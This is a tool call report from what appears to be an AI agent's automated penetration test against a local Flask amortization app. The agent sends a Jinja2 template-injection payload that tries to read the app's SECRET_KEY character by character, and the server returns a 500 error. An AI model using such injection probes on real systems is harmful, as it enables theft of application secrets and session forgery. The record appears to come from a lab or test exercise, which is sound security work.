# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4
- **Identifier**: probe_config_keys_via_pipe
- **Call ID**: 3KYrTYwwG8ytKbkobMthGHh1TPM

## Parameters

Parameter generation took **28.17s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "probe_config_keys_via_pipe",
  "params": {
    "url": "http://127.0.0.1:32806/amortization",
    "method": "GET",
    "query-params": "term=(config['SECRET_KEY']|list)[0]=='S'+1",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.asvXWA.Q_BNhi2TICT5iTG1KoWAkFvELXI",
    "redirect-times": 0,
    "timeout": 10,
    "show-request": "yes"
  },
  "call_expectations": "~3s, success if 200 with 1139 bytes (pipe |list works on strings, confirming pipe filters are available); 500 means pipe filter blocked; this tests whether we can use Jinja2 filters to enumerate config keys without function calls"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.asvXWA.Q_BNhi2TICT5iTG1KoWAkFvELXI'
https: auto
method: GET
query-params: term=(config['SECRET_KEY']|list)[0]=='S'+1
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32806/amortization
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32806/amortization)
[info] request packet (324 bytes):
GET /amortization?term=%28config%5B%27SECRET_KEY%27%5D%7Clist%29%5B0%5D%3D%3D%27S%27%2B1 HTTP/1.1
Host: 127.0.0.1:32806
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.asvXWA.Q_BNhi2TICT5iTG1KoWAkFvELXI


[info] remote 127.0.0.1:32806 is open
[info] dns: 87ns, connect: 235.086µs, server: 13.641545ms, total: 25.100851ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] request packet [size:324] saved to /home/djx/yakit-projects/temp/http-request-2666161146.txt
[info] response packet [size:522] saved to /home/djx/yakit-projects/temp/http-response-3182585894.txt
[info] response packet (522 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Tue, 08 Dec 2026 19:03:01 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

``````````

## STDERR

(empty)
